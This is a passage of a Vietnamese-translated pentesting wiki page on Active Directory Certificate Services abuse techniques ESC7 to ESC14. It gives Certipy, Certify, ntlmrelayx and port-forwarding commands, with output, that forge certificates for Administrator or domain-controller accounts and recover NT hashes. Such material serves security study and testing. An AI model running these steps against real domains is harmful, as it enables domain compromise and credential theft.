Nếu chúng ta đã đáp ứng các điều kiện tiên quyết cho cuộc tấn công này, ta có thể bắt đầu bằng cách **yêu cầu chứng chỉ dựa trên mẫu `SubCA`**.

**Yêu cầu này sẽ bị từ chối**, nhưng chúng ta sẽ lưu khóa riêng và ghi lại ID yêu cầu.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

Với quyền **`Manage CA` và `Manage Certificates`**, sau đó ta có thể **cấp chứng chỉ cho yêu cầu thất bại** bằng lệnh `ca` cùng tham số `-issue-request <request ID>`.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

Cuối cùng, ta có thể **lấy chứng chỉ đã được cấp** bằng lệnh `req` cùng tham số `-retrieve <request ID>`.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Tấn công 3 – Lạm dụng Manage Certificates Extension (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Giải thích

Ngoài các cách lạm dụng ESC7 kinh điển (bật thuộc tính EDITF hoặc phê duyệt các yêu cầu đang chờ), **Certify 2.0** đã hé lộ một kỹ thuật hoàn toàn mới chỉ yêu cầu vai trò *Manage Certificates* (còn gọi là **Certificate Manager / Officer**) trên Enterprise CA.<sup>[[3]](#references)</sup>

Phương thức RPC `ICertAdmin::SetExtension` có thể được thực thi bởi bất kỳ principal nào có quyền *Manage Certificates*.  Mặc dù phương thức này theo truyền thống được các CA hợp pháp dùng để cập nhật phần mở rộng trên các yêu cầu **đang chờ** , kẻ tấn công có thể lạm dụng phương thức này để **thêm một phần mở rộng chứng chỉ không mặc định** (ví dụ: OID Chính sách Cấp chứng chỉ tùy chỉnh như `1.1.1.1`) vào một yêu cầu đang chờ phê duyệt.

Vì mẫu mục tiêu **không xác định giá trị mặc định cho phần mở rộng đó**, CA sẽ KHÔNG ghi đè giá trị do kẻ tấn công kiểm soát khi yêu cầu được cấp. Do đó, chứng chỉ tạo ra sẽ chứa phần mở rộng do kẻ tấn công lựa chọn, có thể:

* Đáp ứng các yêu cầu về Chính sách Ứng dụng / Cấp phát của những mẫu dễ bị tấn công khác (dẫn đến leo thang đặc quyền).
* Chèn thêm EKU hoặc chính sách cấp cho chứng chỉ mức độ tin cậy ngoài dự kiến trong các hệ thống bên thứ ba.

Tóm lại, quyền *Manage Certificates* – trước đây được xem là nửa “ít quyền lực hơn” của ESC7 – giờ đây có thể được tận dụng để leo thang đặc quyền toàn diện hoặc duy trì quyền truy cập lâu dài, mà không cần thay đổi cấu hình CA hay yêu cầu quyền *Manage CA* hạn chế hơn.

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Lạm dụng kỹ thuật này với Certify 2.0

1. **Gửi yêu cầu chứng chỉ để yêu cầu đó vẫn ở trạng thái *đang chờ*.** Có thể buộc điều này bằng một mẫu yêu cầu phê duyệt của người quản lý:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Thêm phần mở rộng tùy chỉnh vào yêu cầu đang chờ** bằng lệnh `manage-ca` mới:
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   Nếu mẫu chưa định nghĩa phần mở rộng Chính sách Cấp chứng chỉ, giá trị trên sẽ được giữ lại sau khi cấp.

3. **Cấp yêu cầu** (nếu vai trò của bạn cũng có quyền phê duyệt *Manage Certificates* ) hoặc chờ người vận hành phê duyệt. Sau khi được cấp, hãy tải chứng chỉ xuống:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. Chứng chỉ tạo ra giờ đây chứa OID chính sách cấp phát độc hại và có thể được sử dụng trong các cuộc tấn công tiếp theo (ví dụ: ESC13, leo thang đặc quyền trong miền, v.v.).

> LƯU Ý: Có thể thực hiện cùng cuộc tấn công bằng Certipy ≥ 4.7 thông qua lệnh `ca` và tham số `-set-extension`.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>Chuyển tiếp NTLM đến các điểm cuối HTTP của AD CS – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Giải thích

> [!TIP]
> Trong các môi trường **đã cài đặt AD CS**, nếu có **điểm cuối đăng ký web dễ bị tấn công** và ít nhất một **mẫu chứng chỉ được công bố** cho phép **máy tính trong miền đăng ký chứng chỉ và xác thực máy khách** (chẳng hạn mẫu mặc định **`Machine`** ), thì kẻ tấn công có thể **xâm nhập bất kỳ máy tính nào có dịch vụ spooler đang hoạt động**!

AD CS hỗ trợ một số **phương thức đăng ký dựa trên HTTP** , được cung cấp thông qua các vai trò máy chủ bổ sung mà quản trị viên có thể cài đặt. Các giao diện đăng ký chứng chỉ dựa trên HTTP này dễ bị **tấn công chuyển tiếp NTLM**. Kẻ tấn công trên một **máy đã bị xâm nhập có thể mạo danh bất kỳ tài khoản AD nào xác thực bằng NTLM đến**. Trong khi mạo danh tài khoản nạn nhân, kẻ tấn công có thể truy cập các giao diện web này để **yêu cầu chứng chỉ xác thực máy khách bằng mẫu chứng chỉ `User` hoặc `Machine`**.

- **Giao diện đăng ký qua web** (một ứng dụng ASP cũ có tại `http://<caserver>/certsrv/`), theo mặc định chỉ sử dụng HTTP, không cung cấp khả năng bảo vệ trước các cuộc tấn công chuyển tiếp NTLM. Ngoài ra, giao diện này chỉ cho phép xác thực NTLM thông qua tiêu đề HTTP Authorization, khiến các phương thức xác thực an toàn hơn như Kerberos không thể áp dụng.
- Theo mặc định, **Dịch vụ đăng ký chứng chỉ** (CES), Dịch vụ web **Chính sách đăng ký chứng chỉ** (CEP) và **Dịch vụ đăng ký thiết bị mạng** (NDES) hỗ trợ xác thực Negotiate thông qua tiêu đề HTTP Authorization. Xác thực Negotiate **hỗ trợ cả hai** giao thức Kerberos và **NTLM**, cho phép kẻ tấn công **hạ cấp xuống** xác thực NTLM trong các cuộc tấn công chuyển tiếp. Mặc dù các dịch vụ web này bật HTTPS theo mặc định, chỉ HTTPS thôi **không bảo vệ được trước các cuộc tấn công chuyển tiếp NTLM**. Chỉ có thể bảo vệ các dịch vụ HTTPS khỏi các cuộc tấn công chuyển tiếp NTLM khi kết hợp HTTPS với liên kết kênh. Đáng tiếc là AD CS không kích hoạt Extended Protection for Authentication trên IIS, tính năng cần thiết cho liên kết kênh.<sup>[[6]](#references)</sup>

Một **vấn đề** thường gặp với các cuộc tấn công chuyển tiếp NTLM là **thời hạn ngắn của phiên NTLM** và việc kẻ tấn công không thể tương tác với các dịch vụ **yêu cầu ký NTLM**.

Tuy nhiên, có thể khắc phục hạn chế này bằng cách khai thác cuộc tấn công chuyển tiếp NTLM để lấy chứng chỉ của người dùng, vì thời hạn hiệu lực của chứng chỉ quyết định thời lượng phiên và chứng chỉ có thể được sử dụng với các dịch vụ **bắt buộc ký NTLM**. Để biết hướng dẫn sử dụng chứng chỉ bị đánh cắp, hãy tham khảo:


{{#ref}}
account-persistence.md
{{#endref}}

Một hạn chế khác của các cuộc tấn công chuyển tiếp NTLM là **tài khoản nạn nhân phải xác thực với máy do kẻ tấn công kiểm soát**. Kẻ tấn công có thể chờ hoặc tìm cách **buộc** quá trình xác thực này:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Khai thác**

[**Certify**](https://github.com/GhostPack/Certify)’s `cas` liệt kê các **điểm cuối HTTP AD CS đang bật**:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

Thuộc tính `msPKI-Enrollment-Servers` được các Tổ chức phát hành chứng chỉ (CA) doanh nghiệp sử dụng để lưu trữ các điểm cuối Dịch vụ đăng ký chứng chỉ (CES). Có thể phân tích cú pháp và liệt kê các điểm cuối này bằng công cụ **Certutil.exe**:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Khai thác bằng Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Khai thác bằng [Certipy](https://github.com/ly4k/Certipy)

Theo mặc định, Certipy gửi yêu cầu chứng chỉ dựa trên mẫu `Machine` hoặc `User`, tùy vào việc tên tài khoản được chuyển tiếp có kết thúc bằng `$` hay không. Có thể chỉ định mẫu khác bằng tham số `-template`.

Sau đó có thể sử dụng kỹ thuật như [PetitPotam](https://github.com/ly4k/PetitPotam) để ép buộc xác thực. Khi xử lý bộ điều khiển miền, cần chỉ định `-template DomainController`.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Không có Phần mở rộng Bảo mật - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Giải thích

Giá trị **`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) của **`msPKI-Enrollment-Flag`**, được gọi là ESC9, loại bỏ phần mở rộng SID `szOID_NTDS_CA_SECURITY_EXT` khỏi chứng chỉ. Các ví dụ ESC9 cũ dựa vào hành vi tương thích của KDC (`StrongCertificateBindingEnforcement=1`) hoặc một lộ trình ánh xạ Schannel yếu riêng biệt. Giá trị `1` là **thiết lập tương thích cũ**, không phải mặc định hiện tại: Microsoft cho biết tùy chọn ghi đè KDC đã ngừng được hỗ trợ kể từ bản cập nhật bảo mật Windows ngày 9 tháng 9 năm 2025. Hãy kiểm tra bản cập nhật thực tế của mục tiêu và điểm cuối xác thực trước khi áp dụng hướng dẫn cũ.<sup>[[7]](#references)</sup> Xem [hướng dẫn triển khai của Microsoft](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Các điều kiện khiến việc thiết lập cờ này trở nên đáng kể bao gồm:

- Trên KDC cũ còn tương thích, chính sách liên kết chứng chỉ hiệu lực cho phép ánh xạ; hoặc điểm cuối Schannel bật riêng ánh xạ UPN thông qua bit `0x4` của `CertificateMappingMethods`.
- Chứng chỉ được đánh dấu bằng cờ `CT_FLAG_NO_SECURITY_EXTENSION` trong thiết lập `msPKI-Enrollment-Flag`.
- Chứng chỉ chỉ định một EKU xác thực máy khách bất kỳ.
- Có quyền `GenericWrite` đối với một tài khoản bất kỳ để xâm phạm tài khoản khác.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Kịch bản khai thác

Giả sử `John@corp.local` có quyền `GenericWrite` đối với `Jane@corp.local`, với mục tiêu xâm phạm `Administrator@corp.local`. Mẫu chứng chỉ `ESC9`, mà `Jane@corp.local` được phép đăng ký, được cấu hình với cờ `CT_FLAG_NO_SECURITY_EXTENSION` trong thiết lập `msPKI-Enrollment-Flag`.

Đầu tiên, lấy mã băm của `Jane` bằng Shadow Credentials nhờ quyền `GenericWrite` của `John`:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Sau đó, sửa đổi `userPrincipalName` của `Jane` thành `Administrator`, cố ý bỏ phần tên miền `@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Việc sửa đổi này không vi phạm các ràng buộc, vì `Administrator@corp.local` vẫn khác với `userPrincipalName` của `Administrator`.

Tiếp theo, yêu cầu mẫu chứng chỉ `ESC9` dễ bị tấn công với tư cách `Jane`:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Có thể thấy `userPrincipalName` trong chứng chỉ phản ánh `Administrator`, không có “object SID”.

Sau đó, khôi phục `userPrincipalName` của `Jane` về giá trị ban đầu là `Jane@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Giờ đây, thử xác thực bằng chứng chỉ đã cấp sẽ trả về mã băm NT của `Administrator@corp.local`. Lệnh phải bao gồm `-domain <domain>` vì chứng chỉ không chỉ định tên miền:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Ánh xạ chứng chỉ yếu - ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Giải thích

Hai chính sách ánh xạ chứng chỉ riêng biệt thường được đề cập trong ESC10. Hãy kiểm tra thiết lập trên điểm cuối thực sự xử lý xác thực liên quan:

- `CertificateMappingMethods` của Schannel dưới `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` kiểm soát việc ánh xạ chứng chỉ máy khách TLS trên máy chủ ứng dụng. Bit UPN là `0x4`; trên các hệ thống đã cập nhật, giá trị mặc định là `0x18` (`0x8 | 0x10`).
- KDC `StrongCertificateBindingEnforcement` trong `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` trước đây kiểm soát khả năng tương thích liên kết chứng chỉ Kerberos. Giá trị `1` hiện không phải là giá trị mặc định đáng tin cậy, và Microsoft đã ngừng hỗ trợ tùy chọn ghi đè này kể từ bản cập nhật bảo mật Windows ngày 9 tháng 9 năm 2025. Trạng thái của nó không tự mô tả ánh xạ UPN của Schannel.<sup>[[7]](#references)</sup>

**Trường hợp 1**

Trước đây, khi KDC cũ vẫn áp dụng `StrongCertificateBindingEnforcement=0`; hãy kiểm tra mức cập nhật vì tùy chọn ghi đè này không còn được hỗ trợ trên các hệ thống hiện đã cài bản vá.

**Trường hợp 2**

Khi điểm cuối chứng chỉ máy khách Schannel bật bit UPN (`0x4`) của `CertificateMappingMethods`. Đây là thiết đặt riêng biệt với việc thực thi liên kết mạnh của KDC và vẫn cần có chứng chỉ xác thực máy khách có thể đăng ký, cùng với quyền kiểm soát hiệu lực đối với thuộc tính tài khoản được ánh xạ.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Trường hợp lạm dụng 1

Trong một triển khai cũ mà KDC vẫn áp dụng `StrongCertificateBindingEnforcement=0`, quyền kiểm soát `userPrincipalName` của một tài khoản có thể là một phần của đường dẫn ánh xạ yếu sang tài khoản khác. Cần kiểm tra riêng việc đăng ký chứng chỉ, ánh xạ, danh tính mục tiêu và xác thực thành công; riêng ACE `GenericWrite` hoặc giá trị registry không đủ để chứng minh đã chiếm quyền.

Ví dụ, khi có quyền `GenericWrite` đối với `Jane@corp.local`, kẻ tấn công nhắm tới việc xâm nhập `Administrator@corp.local`. Quy trình này tương tự ESC9, cho phép sử dụng bất kỳ mẫu chứng chỉ nào.

Trước tiên, lấy hash của `Jane` bằng Shadow Credentials, khai thác quyền `GenericWrite`.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Tiếp theo, đổi `userPrincipalName` của `Jane` thành `Administrator`, cố ý bỏ phần `@corp.local` để tránh vi phạm ràng buộc.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Sau đó, yêu cầu chứng chỉ cho phép xác thực máy khách với tư cách `Jane`, sử dụng mẫu `User` mặc định.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Sau đó, khôi phục `userPrincipalName` của `Jane` về giá trị ban đầu là `Jane@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Xác thực bằng chứng chỉ đã lấy được sẽ trả về hash NT của `Administrator@corp.local`; cần chỉ định miền trong lệnh vì chứng chỉ không chứa thông tin miền.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Trường hợp lạm dụng 2

Khi `CertificateMappingMethods` có cờ bit `UPN` (`0x4`), tài khoản A có quyền `GenericWrite` có thể xâm nhập bất kỳ tài khoản B nào không có thuộc tính `userPrincipalName`, bao gồm tài khoản máy và tài khoản quản trị viên miền tích hợp sẵn `Administrator`.

Ở đây, mục tiêu là xâm nhập `DC$@corp.local`, bắt đầu bằng việc lấy hash của `Jane` thông qua Shadow Credentials, khai thác quyền `GenericWrite`.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

Sau đó, đặt `userPrincipalName` của `Jane` thành `DC$@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

Yêu cầu chứng chỉ xác thực máy khách với tư cách `Jane`, sử dụng mẫu `User` mặc định.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Sau quy trình này, khôi phục `userPrincipalName` của `Jane` về giá trị ban đầu.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Để xác thực qua Schannel, sử dụng tùy chọn `-ldap-shell` của Certipy; kết quả cho biết xác thực thành công với tư cách `u:CORP\DC$`.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Thông qua LDAP shell, các lệnh như `set_rbcd` cho phép thực hiện các cuộc tấn công Ủy quyền bị giới hạn dựa trên tài nguyên (RBCD), có khả năng xâm nhập bộ điều khiển miền.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Lỗ hổng này cũng ảnh hưởng đến mọi tài khoản người dùng không có `userPrincipalName` hoặc giá trị này không khớp với `sAMAccountName`. Tài khoản mặc định `Administrator@corp.local` là mục tiêu hàng đầu do có quyền LDAP cao và theo mặc định không có `userPrincipalName`.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>Chuyển tiếp NTLM đến ICPR - ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Giải thích

Nếu Máy chủ CA không được cấu hình với `IF_ENFORCEENCRYPTICERTREQUEST`, có thể thực hiện các cuộc tấn công chuyển tiếp NTLM mà không cần ký thông qua dịch vụ RPC. [Tham khảo tại đây](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

Bạn có thể dùng `certipy` để kiểm tra xem `Enforce Encryption for Requests` có bị tắt hay không; certipy sẽ hiển thị các lỗ hổng `ESC11`.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Kịch bản khai thác

Cần thiết lập một máy chủ chuyển tiếp:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Lưu ý: Đối với bộ điều khiển miền, phải chỉ định `-template` trong DomainController.

Hoặc sử dụng [bản fork impacket của sploutchy](https://github.com/sploutchy/impacket):

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Truy cập shell vào CA ADCS với YubiHSM - ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Giải thích

Quản trị viên có thể thiết lập Cơ quan cấp chứng chỉ để lưu trữ khóa trên thiết bị ngoài, chẳng hạn như "Yubico YubiHSM2".

Nếu thiết bị USB được kết nối với máy chủ CA qua cổng USB, hoặc thông qua máy chủ thiết bị USB nếu máy chủ CA là máy ảo, thì cần có khóa xác thực (đôi khi được gọi là "mật khẩu") để Nhà cung cấp lưu trữ khóa tạo và sử dụng khóa trong YubiHSM.

Khóa/mật khẩu này được lưu trữ dưới dạng văn bản thuần trong registry tại `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword`.

Tham khảo [tại đây](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Kịch bản khai thác

Nếu khóa riêng của CA được lưu trên thiết bị USB vật lý, bạn có thể khôi phục khóa khi đã có quyền truy cập shell.

Trước tiên, bạn cần lấy chứng chỉ CA (đây là thông tin công khai), sau đó:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Cuối cùng, dùng lệnh certutil `-sign` để tạo giả một chứng chỉ tùy ý mới bằng chứng chỉ CA và khóa riêng của nó.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Lạm dụng liên kết nhóm OID - ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Giải thích

Thuộc tính `msPKI-Certificate-Policy` cho phép thêm chính sách cấp phát vào mẫu chứng chỉ. Có thể tìm thấy các đối tượng `msPKI-Enterprise-Oid` chịu trách nhiệm về các chính sách cấp phát trong Ngữ cảnh đặt tên cấu hình (CN=OID,CN=Public Key Services,CN=Services) của vùng chứa PKI OID. Có thể liên kết chính sách với một nhóm AD bằng thuộc tính `msDS-OIDToGroupLink` của đối tượng này, cho phép hệ thống cấp quyền cho người dùng xuất trình chứng chỉ như thể họ là thành viên của nhóm. [Tham khảo tại đây](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

Nói cách khác, khi người dùng có quyền đăng ký chứng chỉ và chứng chỉ được liên kết với một nhóm OID, người dùng có thể kế thừa các đặc quyền của nhóm này.

Dùng [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1) để tìm OIDToGroupLink:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Kịch bản lạm dụng

Tìm quyền của người dùng mà bạn có thể sử dụng `certipy find` hoặc `Certify.exe find /showAllPermissions`.

Nếu `John` có quyền đăng ký `VulnerableTemplate`, người dùng có thể kế thừa các đặc quyền của nhóm `VulnerableGroup`.

Người dùng chỉ cần chỉ định mẫu, rồi sẽ nhận được chứng chỉ có các quyền OIDToGroupLink.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Lạm dụng ánh xạ chứng chỉ tường minh — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Giải thích

Phần mô tả tại https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping rất đầy đủ. Dưới đây là trích dẫn nguyên văn.<sup>[[14]](#references)</sup>

ESC14 đề cập đến các lỗ hổng phát sinh từ “ánh xạ chứng chỉ tường minh yếu”, chủ yếu do sử dụng sai hoặc cấu hình không an toàn thuộc tính `altSecurityIdentities` trên tài khoản người dùng hoặc máy tính trong Active Directory. Thuộc tính đa giá trị này cho phép quản trị viên liên kết thủ công chứng chỉ X.509 với tài khoản AD nhằm mục đích xác thực. Khi được điền, các ánh xạ tường minh này có thể ghi đè logic ánh xạ chứng chỉ mặc định, vốn thường dựa vào UPN hoặc tên DNS trong SAN của chứng chỉ, hoặc SID được nhúng trong phần mở rộng bảo mật `szOID_NTDS_CA_SECURITY_EXT`.

Ánh xạ “yếu” xảy ra khi giá trị chuỗi dùng trong thuộc tính `altSecurityIdentities` để nhận diện chứng chỉ quá rộng, dễ đoán, dựa vào các trường chứng chỉ không duy nhất hoặc sử dụng các thành phần chứng chỉ dễ bị giả mạo. Nếu kẻ tấn công có thể lấy được hoặc tạo một chứng chỉ có các thuộc tính khớp với ánh xạ tường minh được xác định yếu như vậy cho một tài khoản có đặc quyền, họ có thể dùng chứng chỉ đó để xác thực và mạo danh tài khoản ấy.

Ví dụ về các chuỗi ánh xạ `altSecurityIdentities` có khả năng yếu gồm:

- Chỉ ánh xạ theo Tên chung (CN) phổ biến của Chủ thể: ví dụ `X509:<S>CN=SomeUser`. Kẻ tấn công có thể lấy được chứng chỉ có CN này từ một nguồn kém an toàn hơn.
- Sử dụng Tên phân biệt (DN) của Nhà phát hành hoặc DN của Chủ thể quá chung chung mà không có thông tin định danh bổ sung như số sê-ri cụ thể hoặc mã định danh khóa chủ thể: ví dụ `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Sử dụng các mẫu dễ đoán khác hoặc mã định danh phi mật mã mà kẻ tấn công có thể đáp ứng trong một chứng chỉ mà họ có thể lấy hợp pháp hoặc giả mạo (nếu họ đã xâm nhập CA hoặc tìm thấy một mẫu dễ bị tấn công như trong ESC1).

Thuộc tính `altSecurityIdentities` hỗ trợ nhiều định dạng ánh xạ, chẳng hạn như:

- `X509:<I>IssuerDN<S>SubjectDN` (ánh xạ theo DN đầy đủ của Nhà phát hành và Chủ thể)
- `X509:<SKI>SubjectKeyIdentifier` (ánh xạ theo giá trị phần mở rộng Mã định danh khóa chủ thể của chứng chỉ)
- `X509:<SR>SerialNumberBackedByIssuerDN` (ánh xạ theo số sê-ri, ngầm định được định danh bằng DN của Nhà phát hành) - đây không phải định dạng tiêu chuẩn; thông thường sẽ là `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (ánh xạ theo tên RFC822, thường là địa chỉ email, từ SAN)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (ánh xạ theo hàm băm SHA1 của khóa công khai thô trong chứng chỉ - nhìn chung là mạnh)

